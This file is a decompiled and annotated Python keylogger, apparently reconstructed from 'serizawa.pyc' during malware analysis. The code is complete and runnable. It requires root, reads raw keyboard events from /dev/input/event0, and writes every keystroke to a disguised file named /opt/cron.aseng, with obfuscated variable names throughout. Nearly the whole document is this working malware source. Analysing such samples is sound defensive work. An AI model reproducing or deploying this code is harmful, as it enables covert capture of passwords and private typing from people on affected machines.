#!/usr/bin/env python3
# Reconstructed malware code from serizawa.pyc
# This is a KEYLOGGER that captures keyboard input

import struct
import sys
import os

streya = '/dev/input/event0'  # Keyboard input device
pvut = '/opt/cron.aseng'      # Output file for captured keystrokes
strc = 'QQHHi'                # Struct format for input_event
evo = struct.calcsize(strc)   # Size of input_event struct (24 bytes)

def prm():
    """Check permissions - must be root and /dev/input/event0 must exist"""
    if os.geteuid() != 0:
        sys.exit(1)
    if not os.path.exists(streya):
        sys.exit(1)

def kst():
    """Keylogger function - reads from keyboard device and logs to file"""
    ec = 0
    try:
        with open(streya, 'rb') as diva:  # Open keyboard device
            with open(pvut, 'ab') as of:   # Open output file in append mode
                while True:
                    evd = diva.read(evo)   # Read one input_event struct
                    if len(evd) < evo:
                        continue
                    of.write(evd)          # Write raw event data to file
                    of.flush()
                    ec += 1
    except KeyboardInterrupt:
        sys.exit(1)
    except PermissionError:
        print("Can't run.")
        sys.exit(1)
    except Exception as e:
        print("Much err.")
        sys.exit(1)

def main():
    prm()
    kst()

if __name__ == '__main__':
    main()
